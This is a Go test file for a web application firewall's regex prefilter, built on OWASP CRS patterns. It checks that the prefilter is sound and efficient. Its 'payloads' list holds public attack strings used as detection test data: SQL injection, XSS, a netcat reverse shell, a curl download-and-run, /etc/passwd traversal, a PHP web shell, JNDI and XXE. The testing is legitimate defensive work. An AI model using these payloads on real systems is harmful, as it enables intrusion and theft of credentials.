package rxengine

import (
	"bufio"
	"math/rand"
	"os"
	"regexp/syntax"
	"strings"
	"testing"
	"unicode"

	"github.com/corazawaf/coraza/v3/experimental/plugins/plugintypes"
	re2 "github.com/wasilibs/go-re2"
	"github.com/wasilibs/go-re2/experimental"
)

func crsPatterns(t *testing.T) []string {
	t.Helper()
	f, err := os.Open("testdata/crs-rx-patterns.txt")
	if err != nil {
		t.Fatal(err)
	}
	defer f.Close()
	var out []string
	sc := bufio.NewScanner(f)
	sc.Buffer(make([]byte, 1<<20), 1<<20)
	for sc.Scan() {
		if l := sc.Text(); l != "" && !strings.HasPrefix(l, "# ") {
			out = append(out, l)
		}
	}
	return out
}

// compileLikeOperator compiles a pattern exactly as newRE2RX does.
func compileLikeOperator(t *testing.T, p string) *re2.Regexp {
	t.Helper()
	if matchesArbitraryBytes("(?sm)" + p) {
		re, err := experimental.CompileLatin1(p)
		if err != nil {
			t.Fatalf("compile latin1 %q: %v", p, err)
		}
		return re
	}
	re, err := re2.Compile("(?sm)" + p)
	if err != nil {
		t.Fatalf("compile %q: %v", p, err)
	}
	return re
}

// gen produces a random string that tends to match re (not guaranteed: assertions are ignored).
func gen(r *rand.Rand, re *syntax.Regexp, b *strings.Builder) {
	switch re.Op {
	case syntax.OpLiteral:
		for _, c := range re.Rune {
			if re.Flags&syntax.FoldCase != 0 && r.Intn(2) == 0 {
				c = unicode.SimpleFold(c)
			}
			b.WriteRune(c)
		}
	case syntax.OpCharClass:
		if len(re.Rune) == 0 {
			return
		}
		i := r.Intn(len(re.Rune)/2) * 2
		lo, hi := re.Rune[i], re.Rune[i+1]
		if hi > lo+200 {
			hi = lo + 200
		}
		b.WriteRune(lo + rune(r.Intn(int(hi-lo)+1)))
	case syntax.OpAnyChar, syntax.OpAnyCharNotNL:
		b.WriteByte(byte(' ' + r.Intn(95)))
	case syntax.OpCapture:
		gen(r, re.Sub[0], b)
	case syntax.OpConcat:
		for _, s := range re.Sub {
			gen(r, s, b)
		}
	case syntax.OpAlternate:
		gen(r, re.Sub[r.Intn(len(re.Sub))], b)
	case syntax.OpStar, syntax.OpPlus, syntax.OpQuest, syntax.OpRepeat:
		lo, hi := 0, 2
		switch re.Op {
		case syntax.OpPlus:
			lo, hi = 1, 3
		case syntax.OpQuest:
			lo, hi = 0, 1
		case syntax.OpRepeat:
			lo, hi = re.Min, re.Max
			if hi < 0 || hi > lo+3 {
				hi = lo + 3
			}
		}
		for n := lo + r.Intn(hi-lo+1); n > 0; n-- {
			gen(r, re.Sub[0], b)
		}
	}
}

var noise = []string{"", " ", "x", "id=", "a b ", "%20", "'", "\"", ";", "\n", "/", "1", "Ab"}

func mutate(r *rand.Rand, s string) string {
	switch r.Intn(4) {
	case 0:
		s = strings.ToUpper(s)
	case 1:
		s = strings.ToLower(s)
	}
	return noise[r.Intn(len(noise))] + s + noise[r.Intn(len(noise))]
}

// Payloads from public attack test strings (not tied to a pattern): every input RE2 matches must
// pass the prefilter.
var payloads = []string{
	"1 UNION SELECT username,password FROM users--", "' OR '1'='1", "1; DROP TABLE users", "admin'--",
	"<script>alert(1)</script>", "<img src=x onerror=alert(1)>", "javascript:alert(1)", "<svg/onload=alert(1)>",
	"; cat /etc/passwd", "| nc -e /bin/sh 10.0.0.1 4444", "$(curl http://x/a.sh)", "`id`", "../../../../etc/passwd",
	"..%2f..%2fetc%2fpasswd", "php://filter/convert.base64-encode/resource=index.php", "<?php system($_GET['c']); ?>",
	"${jndi:ldap://x/a}", "{{7*7}}", "require('child_process').exec('id')", "__proto__[admin]=1", "sleep(5)#",
	"benchmark(10000000,md5(1))", "0x3c736372697074", "AND 1=1", "WAITFOR DELAY '0:0:5'", "/bin/bash -i",
	"powershell -enc AAAA", "cmd.exe /c dir", "<!ENTITY xxe SYSTEM \"file:///etc/passwd\">", "java.lang.Runtime",
	"Content-Type: text/html", "http://169.254.169.254/latest/meta-data/", "wget http://x", "nslookup x",
}

// TestPrefilterSoundness: for every CRS pattern, every generated or payload input that RE2 matches
// must be let through by the prefilter. A failure here is a potential missed detection.
func TestPrefilterSoundness(t *testing.T) {
	r := rand.New(rand.NewSource(20261216))
	pats := crsPatterns(t)
	if len(pats) < 250 {
		t.Fatalf("only %d CRS patterns in testdata", len(pats))
	}
	filtered, matchedInputs := 0, 0
	for _, p := range pats {
		pf := newPrefilter(p)
		if pf != nil {
			filtered++
		}
		re := compileLikeOperator(t, p)
		parsed, perr := syntax.Parse("(?sm)"+p, syntax.Perl)
		var inputs []string
		inputs = append(inputs, payloads...)
		for i := 0; perr == nil && i < 300; i++ {
			var b strings.Builder
			gen(r, parsed, &b)
			inputs = append(inputs, b.String(), mutate(r, b.String()))
		}
		for _, in := range inputs {
			if !re.MatchString(in) {
				continue
			}
			matchedInputs++
			if !pf.mayMatch(in) {
				t.Errorf("UNSOUND: pattern %q matches %q but the prefilter refuses it (lits %v)", p, in, pf.lits)
			}
		}
	}
	t.Logf("%d of %d CRS patterns have a prefilter; %d matching inputs checked", filtered, len(pats), matchedInputs)
	if matchedInputs < 20000 {
		t.Fatalf("generator too weak: only %d matching inputs", matchedInputs)
	}
}

// TestPrefilterSkipsBenignValues: the prefilter must actually avoid RE2 for ordinary field values.
func TestPrefilterSkipsBenignValues(t *testing.T) {
	benign := []string{"SKU-1042", "Ana Perez", "ana@example.org", "9.99", "Please deliver after 5pm", "4821", "true", "price"}
	skipped, total := 0, 0
	for _, p := range crsPatterns(t) {
		pf := newPrefilter(p)
		for _, v := range benign {
			total++
			if !pf.mayMatch(v) {
				skipped++
			}
		}
	}
	t.Logf("benign evaluations skipped: %d of %d (%.0f %%)", skipped, total, 100*float64(skipped)/float64(total))
	if skipped*2 < total {
		t.Fatalf("prefilter skips only %d of %d benign evaluations", skipped, total)
	}
}

func TestPrefilterUnits(t *testing.T) {
	cases := []struct {
		pattern string
		in      string
		want    bool
	}{
		{`(?i)\bselect\b`, "SeLeCt * from t", true},
		{`(?i)\bselect\b`, "hello world", false},
		{`(?i)s(?:elect|leep)\s*\(`, "SLEEP (5)", true},
		{`(?i)s(?:elect|leep)\s*\(`, "sample", false},
		{`(?i)\bselect\b`, "ſelect", true}, // non-ASCII input: always RE2
		{`a+b`, "xaab", true},
		{`.*`, "anything", true}, // no constraint
		{`(?i)union.{0,9}select`, "UNION ALL SELECT", true},
	}
	for _, c := range cases {
		if got := newPrefilter(c.pattern).mayMatch(c.in); got != c.want {
			t.Errorf("%q on %q: got %v want %v", c.pattern, c.in, got, c.want)
		}
	}
	if newPrefilter(`.*`) != nil {
		t.Error("an unconstrained pattern got a prefilter")
	}
	if newPrefilter(`(?i)union`).mayMatch(strings.Repeat("a", prefilterMaxInput+1)) != true {
		t.Error("long inputs must go to RE2")
	}
}

type mapMemoizer map[string]any

func (m mapMemoizer) Do(key string, fn func() (any, error)) (any, error) {
	if v, ok := m[key]; ok {
		return v, nil
	}
	v, err := fn()
	if err == nil {
		m[key] = v
	}
	return v, err
}

// One prefilter per pattern, shared by every rule and WAF instance that loads it (soak finding: a
// prefilter per rule and per site was the largest share of the live heap).
func TestPrefilterShared(t *testing.T) {
	old := usePrefilter
	usePrefilter = true
	defer func() { usePrefilter = old }()
	m := mapMemoizer{}
	pattern := `(?i)\bunion\b.{0,100}\bselect\b`
	a, err := newRE2RX(plugintypes.OperatorOptions{Arguments: pattern, Memoizer: m})
	if err != nil {
		t.Fatal(err)
	}
	b, _ := newRE2RX(plugintypes.OperatorOptions{Arguments: pattern, Memoizer: m})
	if a.(*re2rx).pf == nil || a.(*re2rx).pf != b.(*re2rx).pf {
		t.Error("the same pattern did not share one prefilter")
	}
	c, _ := newRE2RX(plugintypes.OperatorOptions{Arguments: `.*`, Memoizer: m})
	d, _ := newRE2RX(plugintypes.OperatorOptions{Arguments: `.*`, Memoizer: m})
	if c.(*re2rx).pf != nil || d.(*re2rx).pf != nil {
		t.Error("an unconstrained pattern got a prefilter through the memoizer")
	}
	if newPrefilter(`(?i)union`).byFirst != nil {
		t.Error("a small literal set allocated the first-byte table")
	}
	large := newPrefilter(`(?:a1|b2|c3|d4|e5|f6|g7|h8|i9|j0)`)
	if large == nil || large.small || large.byFirst == nil || !large.mayMatch("xx g7 yy") || large.mayMatch("nothing") {
		t.Error("a large literal set is not filtered through the first-byte table")
	}
}
